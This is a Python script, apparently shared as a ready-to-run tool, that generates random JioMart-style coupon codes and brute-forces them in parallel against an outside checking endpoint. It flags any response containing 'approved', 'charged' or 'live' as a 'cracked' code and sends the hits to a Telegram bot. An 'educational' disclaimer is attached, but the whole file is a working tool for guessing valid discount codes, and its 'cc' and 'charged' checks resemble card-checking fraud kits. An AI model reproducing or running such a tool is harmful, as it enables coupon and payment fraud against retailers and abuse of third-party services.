import random
import string
import requests
import threading
import time
from colorama import Fore, Style, init

# Colorama ko initialize karein
init(autoreset=True)

# --- Configuration ---
THREAD_COUNT = 10  # Ek saath kitne threads chalane hain
TIMEOUT = 30       # API request ke liye timeout (seconds me)

# Locks
print_lock = threading.Lock()
live_coupons_lock = threading.Lock()

def generate_coupon_code():
    """
    Diye gaye pattern ke aadhar par ek naya, random coupon code generate karta hai.
    """
    characters = string.ascii_uppercase + string.digits
    part1 = "4D"
    part2 = str(random.randint(5, 9))
    part3 = ''.join(random.choices(characters, k=7))
    final_code = part1 + part2 + part3
    return final_code

def send_to_telegram(bot_token, chat_id, message):
    """
    Diye gaye message ko Telegram par bhejta hai.
    """
    if not bot_token or not chat_id:
        with print_lock:
            print(Fore.YELLOW + "\nTelegram Bot Token ya Chat ID nahi di gayi hai. Notification skip kiya ja raha hai.")
        return

    api_url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
    payload = {
        'chat_id': chat_id,
        'text': message,
        'parse_mode': 'HTML'
    }
    try:
        response = requests.post(api_url, json=payload, timeout=10)
        with print_lock:
            if response.status_code == 200 and response.json().get('ok'):
                print(Fore.GREEN + "\n✅ LIVE Coupons Telegram par safaltapoorvak bhej diye gaye!")
            else:
                print(Fore.RED + f"\n❌ Telegram par message bhejne mein error aaya: {response.json().get('description', 'Unknown error')}")
    except requests.exceptions.RequestException as e:
        with print_lock:
            print(Fore.RED + f"\n❌ Telegram se connect karne mein error aaya: {e}")

def check_coupon_worker(coupons_to_check, live_coupons_list, thread_id):
    """
    Ek worker jo diye gaye coupons ko API par check karta hai.
    """
    while True:
        try:
            coupon = coupons_to_check.pop(0)
        except IndexError:
            break # List khali ho gayi

        url = f"https://php-bdad6.wasmer.app/?cc={coupon}&site=test"
        start_time = time.time()
        try:
            response = requests.get(url, timeout=TIMEOUT)
            elapsed = round(time.time() - start_time, 2)
            resp_text = response.text.strip()
            
            # LIVE status ke liye check karein
            if any(x in resp_text.lower() for x in ["approved", "success", "charged", "live"]):
                result_line = f"Cracked by AGE: {coupon}"
                with print_lock:
                    print(f"{Fore.GREEN + Style.BRIGHT}[LIVE {elapsed}s]{Style.RESET_ALL} {result_line} -> Response: {resp_text[:60]}")
                with live_coupons_lock:
                    live_coupons_list.append(result_line)
            else:
                 with print_lock:
                    print(f"{Fore.RED}[DECLINED {elapsed}s]{Style.RESET_ALL} {coupon} -> Response: {resp_text[:60]}")

        except requests.exceptions.RequestException:
            with print_lock:
                print(f"{Fore.RED}[TIMEOUT]{Style.RESET_ALL} {coupon}")


def main():
    """
    User se jankari lekar coupon generate karta hai, check karta hai aur Telegram par bhejta hai.
    """
    print(Fore.CYAN + Style.BRIGHT + "--- JioMart Coupon Code Generator & Checker ---")
    print(Fore.CYAN + "Credit: Alok")
    print(Fore.CYAN + "Purpose: For Educational & Security Demonstration Only\n")

    bot_token = input(Fore.YELLOW + "🤖 Apna Telegram Bot Token daalein: " + Style.RESET_ALL)
    chat_id = input(Fore.YELLOW + "👤 Apna Telegram Chat ID daalein: " + Style.RESET_ALL)

    while True:
        try:
            num_coupons_str = input(Fore.MAGENTA + "\nAap kitne coupon codes generate karna chahte hain? (Number daalein): " + Style.RESET_ALL)
            num_coupons = int(num_coupons_str)
            if num_coupons > 0:
                break
            else:
                print(Fore.RED + "Please 0 se bada number daalein.")
        except (ValueError, TypeError):
            print(Fore.RED + "Yeh ek valid number nahi hai. Please dobara try karein.")

    print(Fore.BLUE + f"\n⏳ {num_coupons} naye coupon codes generate kiye ja rahe hain...")
    coupons_to_check = [generate_coupon_code() for _ in range(num_coupons)]
    print(Fore.BLUE + f"🔍 Ab in coupons ko check kiya ja raha hai ({THREAD_COUNT} threads ke saath)...\n")

    live_coupons_list = []
    threads = []
    
    for i in range(THREAD_COUNT):
        thread = threading.Thread(target=check_coupon_worker, args=(coupons_to_check, live_coupons_list, i + 1))
        threads.append(thread)
        thread.start()

    for thread in threads:
        thread.join()

    print(Fore.CYAN + Style.BRIGHT + "\nChecking poora hua.")

    if live_coupons_list:
        header = "<b>🔥 LIVE JioMart Coupons Found! 🔥</b>\n\n"
        footer = "\n<i>- Generated & Checked by Alok's Tool</i>"
        coupons_text = "\n".join([f"<code>{line}</code>" for line in live_coupons_list])
        telegram_message = header + coupons_text + footer
        send_to_telegram(bot_token, chat_id, telegram_message)
    else:
        print(Fore.YELLOW + "\n कोई LIVE coupon nahi mila.")

if __name__ == "__main__":
    main()

